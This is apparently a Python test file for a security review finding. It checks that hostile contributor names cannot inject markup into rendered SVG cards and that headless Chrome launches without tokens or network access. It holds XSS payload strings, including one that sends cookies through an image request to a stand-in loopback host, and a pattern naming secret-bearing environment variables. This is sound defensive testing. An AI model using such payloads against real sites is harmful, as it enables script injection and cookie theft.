"""Tests for security review finding C4: a contributor's name must never break out of the SVG it
is drawn in, and headless Chrome must run without tokens and without a network.

A hostile name (quotes, angle brackets, an onload attempt, a javascript: URL) must give SVG that
parses as XML, keeps the text intact and adds no attribute or element. Every Chrome launch must
use a fresh environment with no token-like variable, the dead proxy, a throwaway profile and the
sandbox. Made-up names only; Chrome itself is never started here (a stand-in records the call).
Since 3 Dec 2026 the curator's PNG copies come from resvg instead (tests/test_resvg.py); Chrome
remains for a contributor's preview without resvg and for the forum collage.
"""
import os
import re
import shutil
import subprocess
import sys
import tempfile
import types
import unittest
import xml.etree.ElementTree as ET
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import cards  # noqa: E402
import recognition as R  # noqa: E402

SVG = "{http://www.w3.org/2000/svg}"
HOSTILE = [
    'Ada" onload="new Image().src=\'http://127.0.0.1:9/x?\'+document.cookie;//',
    "Bo' onmouseover='alert(1)' x='",
    "<script>alert(1)</script> & co",
    "]]><svg onload=alert(1)><a href=\"javascript:alert(1)\">x</a>",
    "javascript:alert(document.domain)",
    "Eve\x00\x07\x1b[31m ‮gnp.exe &amp; &#x202E; &lt;b&gt;",
]
TOKEN_NAME = re.compile(r"^(KAGGLE_|HF_|HUGGING_?FACE|GITHUB|GH_)|(_TOKEN|_KEY|_SECRET)$", re.I)
CARD = {"curator": False, "team": "", "strip": b"", "hardest": None, "rare": 0, "attempts": 3,
        "comp_attempts": 0, "fixed": 1, "comp_fixed": 0, "built": 0, "others_ran": 0, "founding": False}


def shape(svg):
    """Each tag with the attribute names it carries anywhere in the document."""
    out = {}
    for el in ET.fromstring(svg).iter():
        out.setdefault(el.tag, set()).update(el.attrib)
    return out


def recognition_svgs(name, team=""):
    card = dict(CARD, team=team)
    return {"card a": R.card_svg(name, card, 10, 2), "card b": R.card_svg(name, card, 10, 2, style="b"),
            "frame": R._frame(name, "CONTRIBUTOR", ['<rect width="1200" height="630" fill="#fff"/>']),
            "badge": R.badge_svg(value=name)}


def cards_svgs(name):
    stats = dict(cards.sample_stats("strong"), name=name, team=name, model_class=name)
    out = {style: cards.render_card(stats, style) for style in cards.STYLES}
    out["badge"] = cards.render_badge(stats)
    return out


class HostileNamesTest(unittest.TestCase):
    def check(self, made, plain, said):
        """made and plain: {label: svg}. said(label, root) returns the texts that must hold the name."""
        for label, svg in made.items():
            with self.subTest(label=label):
                root = ET.fromstring(svg)  # parses as XML
                allowed = shape(plain[label])
                for tag, attrs in shape(svg).items():
                    self.assertIn(tag, allowed, f"new element {tag}")
                    self.assertLessEqual(attrs, allowed[tag], f"new attribute on {tag}")
                for el in root.iter():
                    self.assertFalse([a for a in el.attrib if a.lower().startswith("on")])
                    self.assertFalse([v for a, v in el.attrib.items() if "href" in a])
                self.assertEqual(root.findall(".//" + SVG + "script"), [])
                said(label, root)

    def test_recognition_cards_keep_hostile_names_as_text(self):
        plain = recognition_svgs("Ada Example")
        for raw in HOSTILE:
            name = R.clean(raw, R.NAME_MAX)
            with self.subTest(name=raw[:30]):

                def said(label, root, name=name):
                    if label == "badge":
                        self.assertEqual(root.get("aria-label"), "Gemma 4 community dataset: " + name)
                        self.assertEqual(root.find(SVG + "title").text, "Gemma 4 community dataset: " + name)
                        return
                    want = f"{name}, contributor, {R.TITLE}"
                    self.assertEqual(root.get("aria-label"), want)
                    self.assertEqual(root.find(SVG + "title").text, want)

                self.check(recognition_svgs(name), plain, said)

    def test_the_review_payload_stays_inside_the_attribute(self):
        payload = 'Ada" onload="new Image().src=\'http://127.0.0.1:9/pwned?\'+encodeURIComponent(location.href);//'
        svg = R._frame(R.clean(payload), "CONTRIBUTOR", ['<rect width="1200" height="630" fill="#fff"/>'])
        root = ET.fromstring(svg)
        self.assertEqual(set(root.attrib), {"width", "height", "viewBox", "font-family", "role", "aria-label"})
        self.assertTrue(root.get("aria-label").startswith(payload))
        self.assertIn("&quot;", svg.split(">", 1)[0])

    def test_cards_keep_hostile_names_as_text(self):
        plain = cards_svgs("Ada Example")
        for raw in HOSTILE:
            name = cards.clean(raw)
            with self.subTest(name=raw[:30]):

                def said(label, root, name=name):
                    if label == "badge":
                        return  # the badge holds counts, not names
                    self.assertTrue(root.find(SVG + "title").text.startswith(name), root.find(SVG + "title").text)
                    self.assertTrue(root.get("aria-label").startswith(name))

                self.check(cards_svgs(name), plain, said)

    def test_escape_covers_text_and_both_quotes(self):
        self.assertEqual(cards.esc("a&b<c>d\"e'f"), "a&amp;b&lt;c&gt;d&quot;e&#39;f")
        self.assertEqual(R.xml_escape("\"'<>&"), "&quot;&#39;&lt;&gt;&amp;")
        self.assertEqual(cards.esc("a\x00b\x1bc￾d\ud800e"), "abcde")  # characters XML cannot hold
        for quote in ('"', "'"):
            doc = "<x a=%s%s%s>%s</x>" % (quote, cards.esc(HOSTILE[0] + HOSTILE[1]), quote, cards.esc(HOSTILE[3]))
            el = ET.fromstring(doc)
            self.assertEqual(list(el.attrib), ["a"])
            self.assertEqual(el.get("a"), HOSTILE[0] + HOSTILE[1])
            self.assertEqual(el.text, HOSTILE[3])

    def test_control_characters_go_and_length_is_limited(self):
        for clean in (lambda s: R.clean(s, R.NAME_MAX), cards.clean):
            out = clean("Ada\x00\x07\x1b[2J‮⁦ \x85Lovelace" + "x" * 500)
            self.assertFalse(re.search("[\x00-\x1f\x7f-\x9f‪-‮⁦-⁩]", out), repr(out))
            self.assertLessEqual(len(out), 120)
            self.assertTrue(out.startswith("Ada"))

    def test_markdown_escapes_entities_too(self):
        self.assertEqual(R.md_escape("a &#x202E; <b>"), "a \\&\\#x202E; \\<b\\>")


class ChromeLaunchTest(unittest.TestCase):
    FAKE = {"KAGGLE_API_TOKEN": "KGAT_fake0", "KAGGLE_KEY": "fake1", "KAGGLE_USERNAME": "fake2",
            "HF_TOKEN": "hf_fake3", "HUGGING_FACE_HUB_TOKEN": "fake4", "HUGGINGFACE_TOKEN": "fake5",
            "GITHUB_TOKEN": "fake6", "GH_TOKEN": "fake7", "OPENAI_API_KEY": "fake8", "MY_SERVICE_KEY": "fake9",
            "AWS_SECRET_ACCESS_KEY": "fake10", "DB_SECRET": "fake11", "CLOUDFLARE_API_TOKEN": "fake12",
            "HTTPS_PROXY": "http://fake13:1", "PYTHONPATH": "fake14"}

    def setUp(self):
        self.saved_env = {k: os.environ.get(k) for k in list(self.FAKE) + ["GEMMA_RESVG"]}
        os.environ.update(self.FAKE)
        os.environ["GEMMA_RESVG"] = "none"  # the preview falls back to Chrome only without resvg
        self.calls = []
        self.saved_sub = cards.subprocess
        test = self

        def fake_run(cmd, **kw):
            profile = next(a.split("=", 1)[1] for a in cmd if a.startswith("--user-data-dir="))
            test.calls.append({"cmd": list(cmd), "env": dict(kw.get("env") or {}), "kw": kw,
                               "profile_existed": Path(profile).is_dir()})
            return subprocess.CompletedProcess(cmd, 0)

        cards.subprocess = types.SimpleNamespace(run=fake_run, DEVNULL=subprocess.DEVNULL,
                                                 TimeoutExpired=subprocess.TimeoutExpired)
        self.tmp = Path(tempfile.mkdtemp(prefix="chrome-launch-"))

    def tearDown(self):
        cards.subprocess = self.saved_sub
        for k, v in self.saved_env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        shutil.rmtree(self.tmp, ignore_errors=True)

    def launch_everywhere(self):
        """Every Chrome launch site: cards.render_png (the forum collage, and the preview pack.py
        draws when no resvg is found). recognition.render_png and write_pngs never start Chrome."""
        svg = self.tmp / "card.svg"
        svg.write_text(R._frame(R.clean(HOSTILE[0]), "CONTRIBUTOR", []), encoding="utf-8")
        self.assertFalse(R.render_png(svg, self.tmp / "a.png", 2))  # GEMMA_RESVG is "none"
        self.assertEqual(R.write_pngs([(svg, 1)], jobs=1), 0)
        self.assertEqual(self.calls, [], "the curator's copies have no Chrome fallback")
        cards.render_png("chrome-stand-in", svg, self.tmp / "b.png", 1200, 630)
        cards.write_preview(self.tmp / "preview", [], {"credit_name": HOSTILE[0]})
        self.assertGreaterEqual(len(self.calls), 1)

    def test_the_environment_holds_no_token(self):
        saved = os.environ.get("CHROME_PATH")
        os.environ["CHROME_PATH"] = str(Path(sys.executable))  # write_preview finds "Chrome"
        try:
            self.launch_everywhere()
        finally:
            if saved is None:
                os.environ.pop("CHROME_PATH", None)
            else:
                os.environ["CHROME_PATH"] = saved
        self.assertEqual(len(self.calls), 4)  # 1 + three preview styles
        for call in self.calls:
            env = call["env"]
            self.assertTrue(env, "Chrome gets an explicit environment, not the parent's")
            self.assertEqual([k for k in env if TOKEN_NAME.search(k)], [])
            self.assertEqual([k for k in env if cards.SECRET_ENV.search(k)], [])
            for value in self.FAKE.values():
                self.assertNotIn(value, " ".join(env.values()))
            self.assertLessEqual(set(env), set(cards.CHROME_ENV_KEEP) | set(cards.CHROME_ENV_HOME)
                                 | {k for k in os.environ if k.upper() in cards.CHROME_ENV_KEEP})
            if os.name == "nt" and os.environ.get("SYSTEMROOT"):
                self.assertIn("SYSTEMROOT", {k.upper() for k in env})

    def test_flags_lock_chrome_down(self):
        cards.render_png("chrome-stand-in", self.tmp / "x.svg", self.tmp / "x.png", 1200, 630)
        cards.render_png("chrome-stand-in", self._svg(), self.tmp / "y.png", 1200, 630)
        profiles = []
        for call in self.calls:
            cmd = call["cmd"]
            for flag in ("--proxy-server=http://127.0.0.1:9", "--proxy-bypass-list=<-loopback>",
                         "--disable-extensions", "--no-first-run", "--disable-sync",
                         "--disable-background-networking", "--headless=new"):
                self.assertIn(flag, cmd)
            self.assertFalse([a for a in cmd if "sandbox" in a.lower()], "the sandbox stays on")
            profile = Path(next(a.split("=", 1)[1] for a in cmd if a.startswith("--user-data-dir=")))
            self.assertTrue(call["profile_existed"])
            self.assertFalse(profile.exists(), "the throwaway profile is deleted afterwards")
            self.assertEqual(call["env"]["HOME"], call["env"]["TEMP"])
            self.assertNotEqual(Path(call["env"]["HOME"]).resolve(), Path.home().resolve())
            self.assertIs(call["kw"]["stdin"], subprocess.DEVNULL)
            profiles.append(profile)
        self.assertEqual(len(self.calls), 2)
        self.assertEqual(len(set(profiles)), 2, "a fresh profile per launch")

    def _svg(self):
        svg = self.tmp / "y.svg"
        svg.write_text(R.badge_svg(), encoding="utf-8")
        return svg

    def test_chrome_env_alone(self):
        env = cards.chrome_env(self.tmp)
        self.assertEqual([k for k in env if TOKEN_NAME.search(k)], [])
        self.assertNotIn("HTTPS_PROXY", env)
        self.assertNotIn("PYTHONPATH", env)
        self.assertEqual(env["HOME"], str(self.tmp))


if __name__ == "__main__":
    unittest.main()
